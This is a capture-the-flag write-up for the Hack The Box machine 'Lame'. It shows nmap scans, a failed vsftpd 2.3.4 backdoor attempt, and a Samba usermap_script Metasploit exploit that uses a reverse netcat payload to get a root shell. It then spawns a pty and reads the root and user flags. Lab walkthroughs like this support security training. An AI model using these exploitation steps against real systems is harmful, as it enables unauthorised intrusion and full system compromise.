Lame rated as EASY and categorized as a Linux machine.

1. I Always start with my NMAP scans. The 1st goes fairly quickly, the 2nd goes more in-depth. I write the results out to a file for easier reviewing.
1. NMAP Scan 1
	└─$ `sudo nmap -n -sTV -Pn -F -T5 10.10.10.3 -A -oN /home/kali/Desktop/lame.results`
	Starting Nmap 7.94SVN ( https://nmap.org/ ) at 2024-04-08 18:12 PDT
	Nmap scan report for 10.10.10.3
	Host is up (0.21s latency).
	Not shown: 96 filtered tcp ports (no-response)
	PORT    STATE SERVICE     VERSION
	21/tcp  open  ftp         vsftpd 2.3.4
	|_ftp-anon: Anonymous FTP login allowed (FTP code 230)
	| ftp-syst: 
	|   STAT: 
	| FTP server status:
	|      Connected to 10.10.16.6
	|      Logged in as ftp
	|      TYPE: ASCII
	|      No session bandwidth limit
	|      Session timeout in seconds is 300
	|      Control connection is plain text
	|      Data connections will be plain text
	|      vsFTPd 2.3.4 - secure, fast, stable
	|_End of status
	22/tcp  open  ssh         OpenSSH 4.7p1 Debian 8ubuntu1 (protocol 2.0)
	| ssh-hostkey: 
	|   1024 60:0f:cf:e1:c0:5f:6a:74:d6:90:24:fa:c4:d5:6c:cd (DSA)
	|_  2048 56:56:24:0f:21:1d:de:a7:2b:ae:61:b1:24:3d:e8:f3 (RSA)
	139/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
	445/tcp open  netbios-ssn Samba smbd 3.0.20-Debian (workgroup: WORKGROUP)
	Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
	Aggressive OS guesses: Linux 2.6.23 (91%), DD-WRT v24-sp1 (Linux 2.4.36) (90%), Arris TG862G/CT cable modem (90%), D-Link DAP-1522 WAP, or Xerox WorkCentre Pro 245 or 6556 printer (90%), Dell Integrated Remote Access Controller (iDRAC6) (90%), Linksys WET54GS5 WAP, Tranzeo TR-CPQ-19f WAP, or Xerox WorkCentre Pro 265 printer (90%), Linux 2.4.21 - 2.4.31 (likely embedded) (90%), Linux 2.4.27 (90%), Linux 2.4.7 (90%), Citrix XenServer 5.5 (Linux 2.6.18) (90%)
	No exact OS matches for host (test conditions non-ideal).
	Network Distance: 2 hops
	Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel
	
	Host script results:
	| smb-os-discovery: 
	|   OS: Unix (Samba 3.0.20-Debian)
	|   Computer name: lame
	|   NetBIOS computer name: 
	|   Domain name: hackthebox.gr
	|   FQDN: lame.hackthebox.gr
	|_  System time: 2024-04-09T15:58:53-04:00
	|_clock-skew: mean: 20h46m04s, deviation: 2h49m43s, median: 18h46m03s
	| smb-security-mode: 
	|   account_used: <blank>
	|   authentication_level: user
	|   challenge_response: supported
	|_  message_signing: disabled (dangerous, but default)
	|_smb2-time: Protocol negotiation failed (SMB2)
	
	TRACEROUTE (using proto 1/icmp)
	HOP RTT       ADDRESS
	1   154.32 ms 10.10.16.1
	2   232.05 ms 10.10.10.3
	
	OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
	Nmap done: 1 IP address (1 host up) scanned in 61.81 seconds
	             
1. NMAP Scan 2
	└─$ `sudo nmap -n -sSV -open -Pn -p- -T4 10.10.10.3 -A -oN /home/kali/Desktop/lame.results -append-output`
	Starting Nmap 7.94SVN ( https://nmap.org/ ) at 2024-04-08 18:14 PDT
	Nmap scan report for 10.10.10.3
	Host is up (0.20s latency).
	Not shown: 65530 filtered tcp ports (no-response)
	Some closed ports may be reported as filtered due to --defeat-rst-ratelimit
	PORT     STATE SERVICE     VERSION
	21/tcp   open  ftp         vsftpd 2.3.4
	| ftp-syst: 
	|   STAT: 
	| FTP server status:
	|      Connected to 10.10.16.6
	|      Logged in as ftp
	|      TYPE: ASCII
	|      No session bandwidth limit
	|      Session timeout in seconds is 300
	|      Control connection is plain text
	|      Data connections will be plain text
	|      vsFTPd 2.3.4 - secure, fast, stable
	|_End of status
	|_ftp-anon: Anonymous FTP login allowed (FTP code 230)
	22/tcp   open  ssh         OpenSSH 4.7p1 Debian 8ubuntu1 (protocol 2.0)
	| ssh-hostkey: 
	|   1024 60:0f:cf:e1:c0:5f:6a:74:d6:90:24:fa:c4:d5:6c:cd (DSA)
	|_  2048 56:56:24:0f:21:1d:de:a7:2b:ae:61:b1:24:3d:e8:f3 (RSA)
	139/tcp  open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
	445/tcp  open  netbios-ssn Samba smbd 3.0.20-Debian (workgroup: WORKGROUP)
	3632/tcp open  distccd     distccd v1 ((GNU) 4.2.4 (Ubuntu 4.2.4-1ubuntu4))
	Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
	Aggressive OS guesses: Linux 2.6.23 (92%), DD-WRT v24-sp1 (Linux 2.4.36) (90%), Arris TG862G/CT cable modem (90%), Belkin N300 WAP (Linux 2.6.30) (90%), Control4 HC-300 home controller (90%), D-Link DAP-1522 WAP, or Xerox WorkCentre Pro 245 or 6556 printer (90%), Dell Integrated Remote Access Controller (iDRAC6) (90%), Linksys WET54GS5 WAP, Tranzeo TR-CPQ-19f WAP, or Xerox WorkCentre Pro 265 printer (90%), Linux 2.4.21 - 2.4.31 (likely embedded) (90%), Linux 2.4.27 (90%)
	No exact OS matches for host (test conditions non-ideal).
	Network Distance: 2 hops
	Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel
	
	Host script results:
	| smb-security-mode: 
	|   account_used: <blank>
	|   authentication_level: user
	|   challenge_response: supported
	|_  message_signing: disabled (dangerous, but default)
	|_smb2-time: Protocol negotiation failed (SMB2)
	|_clock-skew: mean: 20h46m01s, deviation: 2h49m43s, median: 18h46m00s
	| smb-os-discovery: 
	|   OS: Unix (Samba 3.0.20-Debian)
	|   Computer name: lame
	|   NetBIOS computer name: 
	|   Domain name: hackthebox.gr
	|   FQDN: lame.hackthebox.gr
	|_  System time: 2024-04-09T16:03:07-04:00
	
	TRACEROUTE (using port 22/tcp)
	HOP RTT       ADDRESS
	1   242.89 ms 10.10.16.1
	2   242.97 ms 10.10.10.3
	
	OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
	Nmap done: 1 IP address (1 host up) scanned in 188.40 seconds
	
1. It looks like the target has both VSFTP v 2.3.4 & Samba running on it. I'll start out with Metasploit
1. 1. VSFTP 2.3.4
1. 1. 1. Tried metasploit module:
			msf6 exploit(unix/ftp/vsftpd_234_backdoor) > run
			[*] 10.10.10.3:21 - Banner: 220 (vsFTPd 2.3.4)
			[*] 10.10.10.3:21 - USER: 331 Please specify the password.
			password
			[*] Exploit completed, but no session was created.
			i. **No Love**
1. 1. SAMBA
1. 1. 1. Trying metasploit module for Samba
		msf6 exploit(multi/samba/usermap_script) > options
		
		Module options (exploit/multi/samba/usermap_script):
		
		   Name     Current Setting  Required  Description
		   ----     ---------------  --------  -----------
		   CHOST                     no        The local client address
		   CPORT                     no        The local client port
		   Proxies                   no        A proxy chain of format type:host:port[,type:host:port][...]
		   RHOSTS   10.10.10.3       yes       The target host(s), see https://docs.metasploit.com/docs/using-metasploit/basics/u
		                                       sing-metasploit.html
		   RPORT    139              yes       The target port (TCP)
		
		
		Payload options (cmd/unix/reverse_netcat):
		
		   Name   Current Setting  Required  Description
		   ----   ---------------  --------  -----------
		   LHOST  tun0             yes       The listen address (an interface may be specified)
		   LPORT  4444             yes       The listen port
		
		
		Exploit target:
		
		   Id  Name
		   --  ----
		   0   Automatic
		
		a. msf6 exploit(multi/samba/usermap_script) > run
		
		[*] Started reverse TCP handler on 10.10.16.6:4444 
		[*] Command shell session 1 opened (10.10.16.6:4444 -> 10.10.10.3:51203) at 2024-04-08 20:00:34 -0700
		
1. whoami
1. 1. root
		b. python -c 'import pty;pty.spawn("/bin/bash")'         
		root@lame:/# 
		c. cat /root/root.txt 
		8b4d****************************
		d. cat /home/makis/user.txt
		100a****************************